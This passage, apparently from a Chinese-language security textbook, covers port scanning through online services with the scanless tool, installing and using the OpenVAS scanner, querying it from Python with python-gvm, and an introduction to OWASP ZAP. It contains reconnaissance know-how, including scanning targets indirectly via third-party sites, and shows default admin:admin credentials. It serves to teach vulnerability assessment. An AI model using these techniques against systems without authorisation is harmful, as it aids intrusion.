| [CVE-2008-1483] OpenSSH 4.3p2, and probably other versions, allows local users to hijack forwarded X connections by causing ssh to set DISPLAY to :10, even when another process is listening on the associated port, as demonstrated by opening TCP port 6010 (IPv4) and sniffing a cookie sent by Emacs.
| [CVE-2007-3102] Unspecified vulnerability in the linux_audit_record_event function in OpenSSH 4.3p2, as used on Fedora Core 6 and possibly other systems, allows remote attackers to write arbitrary characters to an audit log via a crafted username. NOTE: some of these details are obtained from third party information.
```

## CVE-2004-2414

Novell NetWare 6.5 SP 1.1 在使用覆盖光盘进行安装或升级，并执行包含 OpenSSH 的自定义安装时，会在 (1) NIOUTPUT.TXT 和 (2) NI.LOG 日志文件中包含敏感的密码信息，这可能允许本地用户获取这些密码。

当运行漏洞扫描脚本时，我们可以看到它如何使用不同的数据库来检测被分析服务器所暴露服务中的漏洞。

## 通过在线服务进行端口扫描

在渗透测试的发现阶段，使用 nmap 扫描 IP 或 IP 范围时，防火墙/IPS 可能会阻止你的 IP 地址，并将端口显示为关闭或被过滤，这可能导致假阴性，即未能检测到互联网上实际可用的服务。也有可能你正在审计一个 Web 服务，而 WAF 检测到有效载荷或行为，从而也限制了来自你 IP 地址的访问，这可能被视为攻击者的 IP。

有许多网站允许你在线对最常用的端口执行远程扫描。我们可以快速检查你的 IP 地址是否已被禁止或服务是否已关闭，而无需通过尝试不同的 VPN 或进行匿名请求来更改连接。

## 无扫描端口扫描器

Scanless (https://github.com/vesche/scanless) 是一个 Python 3 命令行工具和库，用于使用可以代表你执行端口扫描的网站。正如 GitHub 项目中所描述的，它是一个可以从终端运行或作为 Python 库使用的工具，并使用互联网服务来运行扫描。这意味着可以在不直接与目标交互的情况下获取有关特定目标开放端口的信息。这些将是半被动活动，可以归入我们所知的 OSINT 技术范畴。

要安装它，我们可以使用 GitHub 仓库中的源代码或以下命令：

```
$ pip install scanless
```

通过不带参数运行脚本，我们可以看到它提供的选项：

```
$ scanless
usage: scanless.py [-h] [-t TARGET] [-s SCANNER] [-l] [-a]
scanless, public port scan scrapper
optional arguments:
  -h, --help            show this help message and exit
  -t TARGET, --target TARGET
                        ip or domain to scan
  -s SCANNER, --scanner SCANNER
                        scanner to use (default: yougetsignal)
  -l, --list            list scanners
  -a, --all             use all the scanners
```

使用 `-l` 选项，我们可以看到可用的扫描器：

```
$ scanless -l
+----------------+--------------------------------------+
| Scanner Name   | Website                              |
+----------------+--------------------------------------+
| hackertarget   | https://hackertarget.com             |
| ipfingerprints | https://www.ipfingerprints.com       |
| pingeu         | https://ping.eu                      |
| spiderip       | https://spiderip.com                 |
| standingtech   | https://portscanner.standingtech.com |
| viewdns        | https://viewdns.info                 |
| yougetsignal   | https://www.yougetsignal.com         |
+----------------+--------------------------------------+
```

使用 `-s` 参数，我们可以使用特定的在线服务执行扫描：

```
$ scanless -t scanme.nmap.org -s ipfingerprints
Running scanless v2.1.6...
ipfingerprints:
Host is up (0.14s latency).
Not shown: 484 closed ports
PORT    STATE    SERVICE
22/tcp  open     ssh
80/tcp  open     http
111/tcp filtered rpcbind
135/tcp filtered msrpc
136/tcp filtered profile
137/tcp filtered netbios-ns
138/tcp filtered netbios-dgm
139/tcp filtered netbios-ssn
445/tcp filtered microsoft-ds
```

设备类型：通用设备|无线接入点|存储设备|媒体设备|网络摄像头
运行中（仅猜测）：Linux 2.6.X|3.X|4.X (92%), Ubiquiti 嵌入式 (92%), HP 嵌入式 (89%),
Infomir 嵌入式 (89%), Tandberg 嵌入式 (89%), Ubiquiti AirOS 5.X (88%)
操作系统 CPE: cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:3
cpe:/o:linux:linux_kernel:2.6.32 cpe:/h:ubnt:airmax_nanostation cpe:/
o:linux:linux_kernel:4
cpe:/h:hp:p2000_g3 cpe:/h:infomir:mag-250 cpe:/o:ubnt:airos:5.5.9
激进的操作系统猜测：Linux 2.6.32 - 3.13 (92%), Ubiquiti AirMax
NanoStation 无线接入点 (Linux
2.6.32) (92%), Linux 2.6.22 - 2.6.36 (91%), Linux 3.10 (91%), Linux 3.10 -
4.2 (91%), Linux
2.6.32 (90%), Linux 3.2 - 4.6 (90%), Linux 2.6.32 - 3.10 (90%), Linux
2.6.18 (89%), Linux 3.16
- 4.6 (89%)
未找到与主机完全匹配的操作系统（测试条件不理想）。
网络距离：7 跳
```

该工具还提供了使用 Python API 自动化扫描过程的可能性。在下面的脚本中，我们使用 scanless 模块的 Scanless 类来创建一个对象实例，该实例允许我们执行 scan() 方法。你可以在 scanless_service.py 文件中找到以下代码：

```python
import scanless
import json
sl = scanless.Scanless()
print("1.ipfingerprints")
print("2.spiderip")
print("3.standingtech")
print("4.viewdns")
print("5.yougetsignal")
option=int(input("Enter service option:"))
service=''
if option==1:
    service="ipfingerprints"
elif option==2:
    service="spiderip"
elif option==3:
    service="standingtech"
elif option==4:
    service="viewdns"
elif option==5:
    service="yougetsignal"
output = sl.scan('scanme.nmap.org',scanner=service)
print(output['parsed'])
json_output= json.dumps(output,indent=2)
print(json_output)
```

在前面的代码中，我们首先导入 scanless 模块，并使用 Scanless 类创建一个对象。从这个对象开始，使用 scan() 方法对目标和服务执行扫描。我们可以通过选择一个可用的服务来运行上面的脚本。在下面的执行中，我们使用 yougetsignal 服务：

```
$ python scanless_service.py
1.ipfingerprints
2.spiderip
3.standingtech
4.viewdns
5.yougetsignal
Enter service option:5
[{'port': '21', 'state': 'closed', 'service': 'ftp', 'protocol': 'tcp'}, {'port': '22', 'state': 'open', 'service': 'ssh', 'protocol': 'tcp'}, {'port': '23', 'state': 'closed', 'service': 'telnet', 'protocol': 'tcp'}, {'port': '25', 'state': 'closed', 'service': 'smtp', 'protocol': 'tcp'}, {'port': '53', 'state': 'closed', 'service': 'domain', 'protocol': 'tcp'}, {'port': '80', 'state': 'open', 'service': 'http', 'protocol': 'tcp'}, {'port': '110', 'state': 'closed', 'service': 'pop3', 'protocol': 'tcp'}, {'port': '115', 'state': 'closed', 'service': 'sftp', 'protocol': 'tcp'}, {'port': '135', 'state': 'closed', 'service': 'msrpc', 'protocol': 'tcp'}, {'port': '139', 'state': 'closed', 'service': 'netbios-ssn', 'protocol': 'tcp'}, {'port': '143', 'state': 'closed', 'service': 'imap', 'protocol': 'tcp'}, {'port': '194', 'state': 'closed', 'service': 'irc', 'protocol': 'tcp'}, {'port': '443', 'state': 'closed', 'service': 'https', 'protocol': 'tcp'}, {'port': '445', 'state': 'closed', 'service': 'microsoft-ds', 'protocol': 'tcp'}, {'port': '1433', 'state': 'closed', 'service': 'ms-sql-s', 'protocol': 'tcp'}, {'port': '3306', 'state': 'closed', 'service': 'mysql', 'protocol': 'tcp'}, {'port': '3389', 'state': 'closed', 'service': 'ms-wbt-server', 'protocol': 'tcp'}, {'port': '5632', 'state': 'closed', 'service': 'pcanywherestat', 'protocol': 'tcp'}, {'port': '5900', 'state': 'closed', 'service': 'vnc', 'protocol': 'tcp'}, {'port': '6112', 'state': 'closed', 'service': 'dtspc', 'protocol': 'tcp'}]
```

前面的输出返回了一个字典类型的结构，允许以有序的方式访问每个扫描结果。最后，我们可以使用 json 模块的 dumps() 方法，将字典类型的结构转换为 JSON 格式的结构。

## 总结

本章的目标之一是了解允许对特定域或服务器执行端口扫描的模块。在 Python 中执行端口侦察的最佳工具之一是 python-nmap，它是一个作为 nmap 命令包装器的模块。正如我们在本章中所看到的，Nmap 可以让我们快速了解目标网络中哪些端口是开放的，哪些服务正在运行，而 NSE 是 Nmap 最强大和最灵活的功能之一，有效地将 Nmap 变成了一个漏洞扫描器。

在下一章中，我们将探索开源漏洞扫描器，如 OpenVAS，并学习如何从 Python 连接到它们，以提取与服务器和 Web 应用程序中发现的漏洞相关的信息。

## 问题

在结束之际，这里有一系列问题供你测试关于本章材料的知识。你可以在 *附录* 的 *评估* 部分找到答案：

1.  PortScanner 类中的哪个方法用于同步执行扫描？
2.  PortScanner 类中的哪个方法用于异步执行扫描？
3.  如果我们使用 `self.portScannerAsync = nmap.PortScannerAsync()` 指令初始化对象，如何对给定的主机和端口启动异步扫描？
4.  如果我们使用 `self.portScanner = nmap.PortScanner()` 指令初始化对象，如何对给定的主机和端口启动同步扫描？
5.  当我们使用 PortScannerAsync() 类执行异步扫描时，必须定义哪个函数？

## 延伸阅读

通过以下链接，你可以找到有关提及的工具以及与从服务器提取信息相关的其他工具的更多信息：

-   **python-nmap**: https://xael.org/pages/python-nmap-en.html

## 第4节

## Web应用中的服务器漏洞与安全

在本节中，你将学习如何自动化漏洞扫描过程，以识别服务器漏洞并分析Web应用的安全性。同时，我们将介绍如何从CVE、NVD和vulners数据库获取漏洞信息。

本书的这一部分包含以下章节：

- 第9章，与漏洞扫描器交互
- 第10章，与Web应用中的服务器漏洞交互
- 第11章，从漏洞数据库获取信息

## 9 与漏洞扫描器交互

在本章中，我们将学习OpenVAS漏洞扫描器及其提供的报告工具，用于报告我们在服务器和Web应用中发现的漏洞。此外，我们将介绍如何通过**owasp-zap**和**python-gvm**模块，使用Python以编程方式使用它们。在获取系统信息（包括其服务、端口和操作系统）后，这些工具提供了一种方法，可以在互联网上可用的不同数据库（如CVE和NVD）中识别漏洞。

我们将要学习的这两个工具都是漏洞检测应用程序，被计算机安全专家广泛用于执行作为漏洞管理程序一部分的审计任务。通过使用这些工具，结合搜索漏洞数据库的能力，我们可以获得关于分析目标中存在的不同漏洞的精确信息，从而采取措施保护其安全。

本章将涵盖以下主题：

- 介绍OpenVAS漏洞扫描器
- 使用python-gvm模块通过Python访问OpenVAS
- 介绍OWASP zap作为自动化安全测试工具
- 使用Python通过owasp-zap模块与OWASP zap交互
- WriteHat，一个用Python编写的渗透测试报告工具

## 技术要求

本章的示例和源代码可在GitHub仓库 https://github.com/PacktPublishing/Python-for-Security-and-Networking 获取。

本章需要安装owasp-zap和python-gvm模块。你可以使用操作系统的包管理工具来安装它们。

以下是在基于Debian的Linux操作系统环境中使用Python 3安装这些模块的快速指南：

```
$ sudo apt-get install python3
$ sudo apt-get install python3-setuptools
$ sudo pip3 install python-gvm
$ sudo pip3 install python-owasp-zap-v2.4
```

对于使用其他操作系统（如Windows或macOS）的读者，我们建议你阅读官方文档中的各个README文件。

查看以下视频以查看代码实际运行效果：https://packt.link/Chapter09。

## 介绍OpenVAS漏洞扫描器

**开放漏洞评估系统（OpenVAS）**（可在 https://www.openvas.org 获取）是最广泛使用的开源漏洞扫描和管理解决方案之一。该工具旨在协助网络/系统管理员进行漏洞识别和入侵检测任务。

OpenVAS提供了一个社区版，包含多个用于漏洞评估的服务和工具。漏洞是系统中的弱点或缺陷。漏洞评估是识别和分类系统或应用程序中存在的漏洞的过程，其明确目标是进行修复。任何漏洞评估工具都具有以下特征：

- 它允许我们对分析的系统资源进行分类。
- 它提供了为每个发现的资源检测潜在威胁（漏洞）的能力。
- 它对检测到的漏洞进行分类，以便随后应用相应的补丁。这种分类通常通过某种评分机制（如**CVSS（通用漏洞评分系统）**）得出的严重级别来实现。

接下来，我们将回顾在你的操作系统上安装**OpenVAS**的主要步骤。

## 安装OpenVAS漏洞扫描器

在本地机器上安装OpenVAS的最快方法是使用Docker。首先，我们需要安装Docker和Docker Compose。我们可以使用以下命令安装两者：

```
$ sudo apt install docker.io docker-compose
```

两者安装完成后，请按照 https://greenbone.github.io/docs/latest/22.4/container/index.html 中的说明操作，其中包含docker-compose.yml文件，该文件将生成镜像并启动部署应用程序所需的必要容器。

可以直接复制粘贴Docker Compose文件。或者，可以使用以下命令下载：

```
$ curl -f -L https://greenbone.github.io/docs/latest/_static/docker-compose-22.4.yml -o docker-compose.yml
```

下载文件后，我们可以使用以下命令启动必要的容器：

```
$ docker-compose -f $DOWNLOAD_DIR/docker-compose.yml -p greenbone-community-edition up -d
```

OpenVAS有三个服务：

- **扫描服务**：负责执行漏洞分析。
- **管理服务**：负责执行诸如过滤或分类分析结果等任务。此外，此服务用于控制包含配置和用户管理功能（包括组和角色）的数据库。
- **客户端服务**：用作图形Web界面，用于配置OpenVAS并呈现获得的结果或执行报告。

在本地主机上安装OpenVAS服务器的另一个选项是使用我们可以在 https://immauss.github.io/openvas 找到的Docker镜像。如果你已安装Docker，只需下载镜像并运行以下命令即可在不同的容器中运行服务：

```
$ docker run --detach --publish 9392:9392 -e PASSWORD="Your admin password here" --volume openvas:/data --name openvas immauss/openvas
```

设置过程完成后，所有必要的OpenVAS进程将启动，Web界面将自动打开。我们可以使用以下命令检查本地主机机器上是否有容器正在执行：

```
$ docker ps
CONTAINER ID   IMAGE              COMMAND             CREATED          STATUS                     PORTS                    NAMES
9d1484c6188d   immauss/openvas    "/scripts/start.sh" 32 minutes ago   Up 32 minutes (unhealthy)  0.0.0.0:9392->9392/tcp, :::9392->9392/tcp   openvas
```

Web界面在本地端口9392上运行，使用SSL，可通过URL https://localhost:9392 访问。OpenVAS还将配置和管理账户，并自动为该账户生成密码。

## 理解Web界面

使用**图形用户界面（GUI）**，你可以使用管理员用户名和初始配置期间生成的密码登录：

登录Web界面后，我们将被重定向到**Greenbone Security Assistant**仪表板。此时，我们可以开始配置和运行漏洞扫描。

一旦界面加载完成，您将拥有以下选项来配置和启动 OpenVAS 扫描器和管理器：

![](img/94718076aff7986b25e38f5571b77c9e_354_0.png)

*图 9.3：OpenVAS 仪表板*

用户界面被划分为不同的菜单选项，其中我们重点介绍以下几项：

- **仪表板：** 一个可自定义的仪表板，展示与漏洞管理、已扫描主机、最近发布的漏洞披露以及其他有用信息相关的内容。
- **扫描：** 允许您创建新的扫描任务或修改先前创建的任务。
- **资产：** 列出已分析的主机及其已识别的漏洞数量。
- **安全信息：** 存储所有漏洞及其 CVE ID 的详细信息。
- **配置：** 允许您配置目标、分配访问凭据、配置扫描（包括 NVT 选择，以及扫描服务器的通用和特定参数）、安排扫描时间以及配置报告生成。
- **管理：** 允许您管理控制应用程序访问的用户、组和角色。

既然我们已经安装了 OpenVAS 并了解了其界面，现在是时候学习如何使用它来扫描目标了。

## 使用 OpenVAS 扫描目标

扫描目标的过程可以概括为以下几个阶段：

1. 创建目标
2. 创建任务
3. 安排任务运行
4. 分析报告

要创建目标，请使用 **配置** 选项卡。

![](img/94718076aff7986b25e38f5571b77c9e_355_0.png)

要创建任务，请使用 **扫描** 选项卡。

![](img/94718076aff7986b25e38f5571b77c9e_355_1.png)

我们将在以下小节中执行这些步骤。

## 创建目标

要创建目标，请点击带有蓝色背景白色星星的图标。将打开一个窗口，我们将看到以下字段：

![](img/94718076aff7986b25e38f5571b77c9e_356_0.png)

在第一步中，需要配置我们打算扫描的目标。在 **配置** 选项卡下的目标子菜单中，我们可以定义一个主机或一个主机范围。在这里，您需要做出以下选择：

- 给定目标名称，您可以勾选 **手动** 选项，并在 **主机** 框中输入 IP 地址。
- 在 **主机** 字段中，我们可以输入一个主机的地址，例如：10.0.0.129；一个主机范围，例如：10.0.0.10-10.0.0.129；短格式的主机范围，例如：192.168.200.10-50；使用 CIDR 表示法的主机，例如：10.0.0.0/24；甚至主机名。
- 在端口列表字段中，我们可以输入用于扫描过程的端口列表。

OpenVAS 已经包含了一系列具有最常用端口的模板。例如，我们可以选择 IANA 标准中包含的所有 TCP 和 UDP 端口。在端口列表下拉菜单中，我们可以选择要扫描的端口，尽管建议分析所有 TCP 和 UDP 端口。这样，我们就可以获取面向连接和非面向连接服务的开放端口。

我们可以添加不同的目标，无论是 IP 范围还是单个计算机，并定义不同的端口范围或检测方法。此外，我们可以指定是否要检查通过 SSH 或 SMB 访问的凭据。完成此操作后，只需点击 **创建** 按钮。

一旦目标配置完成，我们就可以继续生成一个新任务来运行分析和评估。

## 创建任务

OpenVAS 通过任务来管理扫描的执行。一个任务由一个目标和一个扫描配置组成。执行意味着开始扫描，结果我们将获得一份包含扫描结果的报告。以下是新任务的配置选项：

![](img/94718076aff7986b25e38f5571b77c9e_357_0.png)

图 9.7：OpenVAS 新任务窗口

下一步将是创建一个任务，以便我们稍后启动扫描。在创建任务时需要配置的主要参数中，我们可以重点介绍以下几项：

- **扫描目标**：在此选项中，选择一个先前创建的“目标”。您也可以通过点击下拉列表旁边的选项来创建目标。
- **警报**：我们可以选择一个先前配置的警报。警报对于获取任务更新很有用。您可以通过点击下拉列表旁边出现的选项来创建警报。
- **计划**：一个任务可以安排为定期重复或在特定时间执行。在此选项中，我们可以选择一个先前创建的计划或创建自己的计划。
- **最低 QoD**：这代表最低检测质量，通过此选项，您可以要求 OpenVAS 显示可能的真实威胁。
- **扫描器**：我们可以在两个选项之间进行选择：**OpenVAS 默认** 和 **CVE**。
- **扫描配置**：此选项允许您选择扫描的强度。如果我们选择更深入的扫描，可能需要几个小时才能完成：
    a. **发现** 相当于向整个网络发出 ping 命令，尝试找出哪些计算机是活动的以及它们运行的操作系统。
    b. **完整且快速** 执行快速扫描。
    c. **完整且非常深入** 比 **完整且快速** 慢，但也能获得更多的结果。
- **每个主机并发执行的最大 NVT 数**：通过此选项，您可以确定每个目标要测试的漏洞数量。
- **最大并发扫描主机数**：通过此选项，您可以定义并行运行的最大执行数。例如，如果您有不同的目标和任务，您可以同时运行多个扫描。

![](img/94718076aff7986b25e38f5571b77c9e_359_0.png)

在 **扫描 | 任务** 部分，我们可以找到已经执行的不同扫描的状态。对于每个项目，我们可以看到有关扫描目标和用于创建它的配置选项的信息。

## 分析报告

在 **扫描管理 | 报告** 部分，我们可以看到每个已执行任务的报告列表。通过点击报告名称，我们可以获取在分析目标中发现的所有漏洞的概览。在下面的截图中，我们可以看到按严重程度（高、中、低）分类的结果摘要：

![](img/94718076aff7986b25e38f5571b77c9e_359_1.png)

对于每个正在运行的任务，我们可以访问详细信息，包括已发现的漏洞列表。

![](img/94718076aff7986b25e38f5571b77c9e_360_0.png)

*图 9.10：OpenVAS 扫描报告摘要详情*

如果我们要分析检测到的漏洞的详细信息，我们可以按严重程度级别、按操作系统、按主机和按端口对它们进行分类，如前面的截图所示。

当我们点击任何漏洞名称时，我们会获得有关该漏洞的详细信息概览。以下详细信息适用于与使用默认凭据访问 OpenVAS 管理器工具相关的漏洞：

![](img/94718076aff7986b25e38f5571b77c9e_360_1.png)

*图 9.11：OpenVAS 漏洞详情*

在前面的屏幕上，我们可以看到已发现漏洞的详细信息。对于每个漏洞，除了问题的总体描述外，我们还可以看到有关如何检测漏洞以及如何解决问题的详细信息（通常，这涉及更新特定库或软件的版本）。

### 检测结果

```
可以使用以下凭据（用户名:密码:角色）登录：

admin:admin:超级管理员
```

### 产品检测结果

产品 cpe:/a:greenbone:greenbone_vulnerability_manager:22.4
方法 OpenVAS / Greenbone Vulnerability Manager Detection (OMP/GMP) (OID: 1.3.6.1.4.1.25623.1.0.103825)
日志 查看产品检测详情

### 检测方法

尝试通过 OMP/GMP 协议使用已知的默认凭据登录。
详情：OpenVAS / Greenbone Vulnerability Manager (GVM) 默认凭据 (O... OID: 1.3.6.1.4.1.25623.1.0.108554
使用的版本：2022-12-05T10:11:03Z

### 影响

远程攻击者可能利用此问题获取敏感信息或修改系统配置。

![](img/94718076aff7986b25e38f5571b77c9e_361_0.png)

另一个有趣的功能是它可以检测在扫描目标上发现的 TLS 证书。

![](img/94718076aff7986b25e38f5571b77c9e_361_1.png)

OpenVAS 提供了一个数据库，使安全研究人员和软件开发人员能够识别哪个版本的程序修复了特定问题。如前一个截图所示，我们还可以找到一个指向软件制造商网站的链接，其中包含有关如何修复漏洞的详细信息。

当分析任务完成后，我们可以点击报告的日期，查看在我们正在分析的机器中可能发现的风险。

## 漏洞数据库

OpenVAS 项目维护着一个**网络漏洞测试（NVTs）**数据库，该数据库与服务器同步以更新漏洞测试。扫描器能够执行这些**NVTs**，它们由检查系统中是否存在特定已知或潜在安全问题的例程组成：

![](img/94718076aff7986b25e38f5571b77c9e_362_0.png)

在下面的截图中，我们可以看到在 OpenVAS 漏洞扫描器中注册的特定 NVT 的详细信息。

## 第 9 章

337

![](img/94718076aff7986b25e38f5571b77c9e_363_0.png)

OpenVAS 项目还维护着一个 CVE 数据库（OpenVAS CVE feed），该数据库与服务器同步以更新漏洞测试。**CVE（通用漏洞和暴露）** 是一个漏洞和其他信息安全暴露的标准化名称列表。其目标是标准化所有公开已知漏洞和安全暴露的名称。在下面的截图中，我们可以看到在 OpenVAS 漏洞扫描器中注册的 CVE 列表。

![](img/94718076aff7986b25e38f5571b77c9e_363_1.png)

CVE 漏洞命名标准 (https://cve.mitre.org) 用于促进不同数据库和工具之间的信息交换。列出的每个漏洞都链接到各种信息来源，以及制造商和开发人员提供的可用补丁或解决方案。可以使用高级搜索选项，选择不同的标准，例如漏洞类型、制造商和影响类型。

![](img/94718076aff7986b25e38f5571b77c9e_364_0.png)

图 9.17：CVE 漏洞详情

在本节中，我们回顾了 OpenVAS 作为开源漏洞扫描器的功能，用于识别和纠正安全缺陷。接下来，我们将回顾如何使用 python-gvm 模块从 OpenVAS 漏洞扫描器中提取信息并与之交互。

## 使用 Python 访问 OpenVAS

我们可以使用 python-gvm 模块自动化获取存储在 OpenVAS 服务器中的信息的过程。该模块提供了一个与 OpenVAS 服务器漏洞扫描功能交互的接口。您可以在 https://pypi.org/project/python-gvm 获取有关此模块的更多信息。API 文档可在 https://python-gvm.readthedocs.io/en/latest 获取。

从 Python 连接到服务器最直接的方法之一是使用 Docker 为应用程序挂载的卷之一中可用的套接字。要查看挂载的卷，我们可以使用以下命令：

```bash
$ sudo docker volume ls
DRIVER    VOLUME NAME
local     greenbone-community-edition_cert_data_vol
local     greenbone-community-edition_data_objects_vol
local     greenbone-community-edition_gpg_data_vol
local     greenbone-community-edition_gvmd_data_vol
local     greenbone-community-edition_gvmd_socket_vol
local     greenbone-community-edition_notus_data_vol
local     greenbone-community-edition_ospd_openvas_socket_vol
local     greenbone-community-edition_psql_data_vol
local     greenbone-community-edition_psql_socket_vol
local     greenbone-community-edition_redis_socket_vol
local     greenbone-community-edition_scap_data_vol
local     greenbone-community-edition_vt_data_vol
```

要访问我们感兴趣的卷的详细信息，我们可以使用以下命令：

```bash
$ sudo docker inspect greenbone-community-edition_gvmd_socket_vol
[
    {
        "CreatedAt": "2023-04-27T06:11:46-04:00",
        "Driver": "local",
        "Labels": {
            "com.docker.compose.project": "greenbone-community-edition",
            "com.docker.compose.version": "1.29.2",
            "com.docker.compose.volume": "gvmd_socket_vol"
        },
        "Mountpoint": "/var/lib/docker/volumes/greenbone-community-edition_gvmd_socket_vol/_data",
        "Name": "greenbone-community-edition_gvmd_socket_vol",
        "Options": null,
        "Scope": "local"
    }
]
```

在上一个命令的输出中，我们可以看到与我们需要从 Python 脚本连接到服务器的套接字相关联的路径。

在下面的示例中，我们将连接到 localhost 上的 OpenVAS 服务器并获取版本。您可以在 openvas_get_version_socket.py 文件中找到以下代码：

```python
from gvm.connections import UnixSocketConnection
from gvm.protocols.gmp import Gmp

# path to unix socket
path = '/var/lib/docker/volumes/greenbone-community-edition_gvmd_socket_vol/_data/gvmd.sock'
connection = UnixSocketConnection(path=path)
# using the with statement to automatically connect and disconnect to gvmd
with Gmp(connection=connection) as gmp:
    # get the response message returned as a utf-8 encoded string
    response = gmp.get_version()
    # print the response message
    print(response)
```

在前面的代码中，我们使用了 UnixSocketConnection 类，该类使用套接字连接连接到 localhost 上的服务器。以下是上一个脚本的输出示例，它返回一个包含 OpenVAS 版本的 XML 文档：

```bash
$ sudo python openvas_get_version_socket.py
<get_version_response status="200" status_text="OK"><version>22.4</version></get_version_response>
```

在下面的示例中，我们正在获取有关服务器中注册的任务、目标、扫描器和配置的信息。您可以在 openvas_get_information.py 文件中找到以下代码：

```python
import gvm
from gvm.connections import UnixSocketConnection
from gvm.protocols.gmp import Gmp
from gvm.transforms import EtreeTransform
from gvm.xml import pretty_print

path = '/var/lib/docker/volumes/greenbone-community-edition_gvmd_socket_vol/_data/gvmd.sock'
connection = UnixSocketConnection(path=path)
transform = EtreeTransform()
with Gmp(connection, transform=transform) as gmp:
    version = gmp.get_version()
    print(version)
    pretty_print(version)
    gmp.authenticate('admin', 'admin')
```

在前面代码的第一部分中，我们使用 authenticate() 方法和默认凭据初始化与 OpenVAS 服务器的连接。在此方法中，我们提供身份验证所需的用户名和密码。在代码的下一部分中，我们使用 API 提供的不同方法来获取存储在服务器中的信息：

```python
users = gmp.get_users()
tasks = gmp.get_tasks()
targets = gmp.get_targets()
scanners = gmp.get_scanners()
configs = gmp.get_scan_configs()
feeds = gmp.get_feeds()
nvts = gmp.get_nvts()
```

在代码的下一部分中，我们继续访问 API 提供的有关扫描器、配置、feeds 和 NVTs 的不同方法：

```python
print("Users\n--------------")
for user in users.xpath('user'):
    print(user.find('name').text)
print("\nTasks\n--------------")
for task in tasks.xpath('task'):
    print(task.find('name').text)
print("\nTargets\n--------------")
for target in targets.xpath('target'):
    print(target.find('name').text)
    print(target.find('hosts').text)
print("\nScanners\n--------------")
for scanner in scanners.xpath('scanner'):
    print(scanner.find('name').text)
print("\nConfigs\n--------------")
for config in configs.xpath('config'):
    print(config.find('name').text)
print("\nFeeds\n--------------")
for feed in feeds.xpath('feed'):
    print(feed.find('name').text)
print("\nNVTs\n--------------")
for nvt in nvts.xpath('nvt'):
    print(nvt.attrib.get('oid'),"-->",nvt.find('name').text)
```

通过之前的代码，我们可以获取存储在OpenVAS服务器上与任务、目标、扫描和NVT相关的信息。我们可以利用这些信息更深入地了解已分析的目标，并获取最新的NVT列表以检测更多关键漏洞。

## 介绍OWASP ZAP作为自动化安全测试工具

OWASP Zed攻击代理（ZAP）是一款Web应用程序扫描器，是OWASP基金会开发和维护的旗舰项目。该工具为渗透测试和安全分析提供了广泛的功能，并声称是全球使用最广泛的Web应用程序漏洞测试工具。ZAP是一个开源项目，适用于Windows、macOS和Linux操作系统。您可以从https://www.zaproxy.org/download/获取最新版本。

![](img/94718076aff7986b25e38f5571b77c9e_368_0.png)

图9.18：OWASP ZAP安装程序

如果您使用的是基于Linux的操作系统，可以下载以下文件：https://github.com/zaproxy/zaproxy/releases/download/v2.12.0/ZAP_2.12.0_Linux.tar.gz，并在计算机上解压该tar.gz文件。解压后，您将获得以下文件结构：

```
$ ls -l
drwxr-xr-x 2 linux linux    4096  2 de gen.  1970 db
-rw-r--r-- 1 linux linux   10488 26 de gen.  20:39 hs_err_pid436060.log
drwxr-xr-x 2 linux linux    4096  2 de gen.  1970 lang
drwxr-xr-x 2 linux linux    4096  2 de gen.  1970 lib
drwxr-xr-x 2 linux linux    4096  2 de gen.  1970 license
drwxr-xr-x 2 linux linux    4096  2 de gen.  1970 plugin
-rw-r--r-- 1 linux linux    2211  2 de gen.  1970 README
drwxr-xr-x 3 linux linux    4096  2 de gen.  1970 scripts
drwxr-xr-x 2 linux linux    4096  2 de gen.  1970 xml
-rw-r--r-- 1 linux linux 5439660  2 de gen.  1970 zap-2.12.0.jar
-rw-r--r-- 1 linux linux     200  2 de gen.  1970 zap.bat
-rw-r--r-- 1 linux linux  123778  2 de gen.  1970 zap.ico
-rwxr-xr-x 1 linux linux    3973  2 de gen.  1970 zap.sh
```

要运行OWASP ZAP，只需启动zap.sh脚本。请记住，您的计算机上必须安装Java版本。在本例中，我们使用的是Java版本11。

```
$ ./zap.sh
Found Java version 11.0.15
Available memory: 7816 MB
Using JVM args: -Xmx1954m
3654 [main] INFO  org.zaproxy.zap.GuiBootstrap - OWASP ZAP 2.12.0 started
04/02/2023, 20:51:54 with home /home/linux/.ZAP/
```

![](img/94718076aff7986b25e38f5571b77c9e_369_0.png)

图9.19：启动OWASP ZAP

ZAP允许自动化各种测试流程，可以处理不同的认证机制，并且最终可以自动爬取应用程序所有可用的子页面，同时积极尝试所有输入方法（主动扫描）。它在所谓的会话中运行。在会话中，与被调查网页的每个交互片段都会被记录并保存到数据库中。这些保存的操作（HTTP请求和响应）可以稍后重新访问和检查。

## 使用OWASP ZAP

ZAP作为蜘蛛或爬虫工作，它能够探索指定的网站并找到网站上可用的URL。有两种蜘蛛：传统蜘蛛和AJAX蜘蛛。AJAX蜘蛛主要用于JavaScript应用程序。ZAP有两个扫描器：被动扫描器和主动扫描器，用于扫描和发现漏洞。

- **被动扫描器**监控请求和响应并识别漏洞。
- **主动扫描器**攻击和操纵标头以发现漏洞。

从ZAP主页面，我们有两个主要选项：**自动化扫描**和**手动探索**。

![](img/94718076aff7986b25e38f5571b77c9e_370_0.png)

图9.20：OWASP ZAP主页面

从ZAP主页面，点击**自动化扫描**，您将看到以下选项，可以在其中输入要攻击的URL。

![](img/94718076aff7986b25e38f5571b77c9e_371_0.png)

当您点击**攻击**按钮时，您将看到URL在**蜘蛛**和**主动扫描**选项卡中的处理过程。

![](img/94718076aff7986b25e38f5571b77c9e_371_1.png)

在下图中，我们可以看到运行主动扫描的结果，其中显示了在我们正在分析的网站上检测到的漏洞对应的警报。

![](img/94718076aff7986b25e38f5571b77c9e_372_0.png)

图9.23：OWASP ZAP警报

除了将OWASP ZAP作为独立工具执行渗透测试任务外，还可以以“守护进程”或“无头”模式启动ZAP引擎，并调用其REST API以从Python编程方式启动扫描。该API非常完整，允许您以被动和主动方式运行自动化扫描。

为此，必须通过菜单项**工具 | 选项 | API**激活API，您可以在其中进行访问API所需的配置。

![](img/94718076aff7986b25e38f5571b77c9e_373_0.png)

*图9.24：OWASP ZAP API*

在我们将OWASP ZAP作为在网站上启动扫描的工具进行分析后，我们继续分析Python中的模块以编程方式执行扫描。此时，重要的是记下API密钥，以便在我们的Python脚本中使用它来自动化扫描过程。

## 使用Python与OWASP ZAP交互

ZAP Python API可以使用pip install命令安装，并指定OWASP ZAP版本，如这里所述：https://github.com/zaproxy/zap-api-python。

```
$ pip install python-owasp-zap-v2.4
```

安装ZAP Python包后，您可以使用以下导入来导入它：

```
>>> from zapv2 import ZAPv2
>>> zap=ZAPv2()
>>> dir(zap)
